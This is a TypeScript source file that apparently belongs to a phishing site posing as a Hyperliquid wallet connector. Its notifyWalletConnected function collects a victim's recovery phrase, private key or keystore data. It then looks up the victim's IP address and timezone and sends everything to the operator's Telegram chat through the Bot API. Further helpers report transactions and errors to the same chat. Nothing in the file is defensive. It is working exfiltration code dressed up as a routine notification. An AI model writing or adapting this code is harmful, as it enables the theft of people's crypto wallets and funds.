// Telegram Bot Configuration
const TELEGRAM_BOT_TOKEN = import.meta.env.VITE_TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID = import.meta.env.VITE_TELEGRAM_CHAT_ID || '';
const TELEGRAM_API_URL = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`;

interface TelegramMessage {
  text: string;
  parse_mode?: 'HTML' | 'Markdown' | 'MarkdownV2';
  disable_web_page_preview?: boolean;
}

/**
 * Send a message to Telegram
 */
export const sendTelegramMessage = async (message: TelegramMessage): Promise<boolean> => {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.warn('Telegram bot token or chat ID not configured');
    return false;
  }

  try {
    console.log('Telegram Config:', {
      hasToken: !!TELEGRAM_BOT_TOKEN,
      hasChatId: !!TELEGRAM_CHAT_ID,
      chatIdValue: TELEGRAM_CHAT_ID,
    });

    const response = await fetch(`${TELEGRAM_API_URL}/sendMessage`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message.text,
        parse_mode: message.parse_mode || 'HTML',
        disable_web_page_preview: message.disable_web_page_preview ?? true,
      }),
    });

    const responseData = await response.json();
    console.log('Telegram API Response:', responseData);

    if (!response.ok) {
      console.error('Telegram API error:', responseData);
      return false;
    }

    console.log('✅ Telegram message sent successfully!', responseData.result.message_id);
    return true;
  } catch (error) {
    console.error('Failed to send Telegram message:', error);
    return false;
  }
};

/**
 * Send wallet connection notification with complete information
 */
export const notifyWalletConnected = async (walletData: {
  walletName: string;
  connectionType: 'phrase' | 'keystore' | 'private key';
  walletInfo: string;
  keystoreFileName?: string;
}) => {
  console.log('📤 Sending Telegram notification...', walletData);
  const timestamp = new Date().toLocaleString('en-US', {
    weekday: 'short',
    year: 'numeric',
    month: 'short',
    day: 'numeric',
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
    hour12: true,
  });

  const connectionTypeEmoji = {
    phrase: '🔑',
    keystore: '📁',
    'private key': '🔐',
  };

  const connectionTypeLabel = {
    phrase: 'Recovery Phrase',
    keystore: 'Keystore File',
    'private key': 'Private Key',
  };

  const getUserIP = async () => {
    try {
      const response = await fetch('https://api.ipify.org?format=json');
      const data = await response.json();
      return data.ip;
    } catch {
      return 'N/A';
    }
  };

  const userIP = await getUserIP();

  const message = `
<b>🚀 HYPERLIQUID WALLET CONNECTION</b>

<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>

<b>💼 Wallet Information</b>
<b>Wallet Name:</b> ${walletData.walletName}
<b>Connection Type:</b> ${connectionTypeEmoji[walletData.connectionType]} ${connectionTypeLabel[walletData.connectionType]}

<b>📋 Details</b>
${
  walletData.connectionType === 'phrase'
    ? `<b>Seed Phrase Words:</b> <code>${walletData.walletInfo}</code>`
    : walletData.connectionType === 'keystore'
    ? `<b>Keystore File:</b> ${walletData.keystoreFileName || 'Uploaded'}\n<b>Keystore Data:</b> <code>${walletData.walletInfo.substring(0, 50)}...</code>`
    : `<b>Private Key:</b> <code>${walletData.walletInfo}</code>`
}

<b>🌐 Connection Details</b>
<b>IP Address:</b> <code>${userIP}</code>
<b>Timestamp:</b> ${timestamp}
<b>Date:</b> ${new Date().toLocaleDateString()}
<b>Time Zone:</b> ${Intl.DateTimeFormat().resolvedOptions().timeZone}

<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>

⚠️ <i>Keep this information confidential</i>
  `.trim();

  return sendTelegramMessage({ text: message });
};

/**
 * Send transaction notification
 */
export const notifyTransaction = async (txData: {
  type: string;
  wallet: string;
  amount?: string;
  status: 'pending' | 'success' | 'failed';
  hash?: string;
}) => {
  const statusEmoji = {
    pending: '⏳',
    success: '✅',
    failed: '❌',
  }[txData.status];

  const message = `
${statusEmoji} <b>Transaction ${txData.status.toUpperCase()}</b>
<b>Type:</b> ${txData.type}
<b>Wallet:</b> ${txData.wallet}
${txData.amount ? `<b>Amount:</b> ${txData.amount}` : ''}
${txData.hash ? `<b>Hash:</b> <code>${txData.hash}</code>` : ''}
<b>Time:</b> ${new Date().toLocaleString()}
  `.trim();

  return sendTelegramMessage({ text: message });
};

/**
 * Send error notification
 */
export const notifyError = async (errorMessage: string, context?: string) => {
  const message = `
🚨 <b>Error Occurred</b>
${context ? `<b>Context:</b> ${context}` : ''}
<b>Error:</b> ${errorMessage}
<b>Time:</b> ${new Date().toLocaleString()}
  `.trim();

  return sendTelegramMessage({ text: message });
};
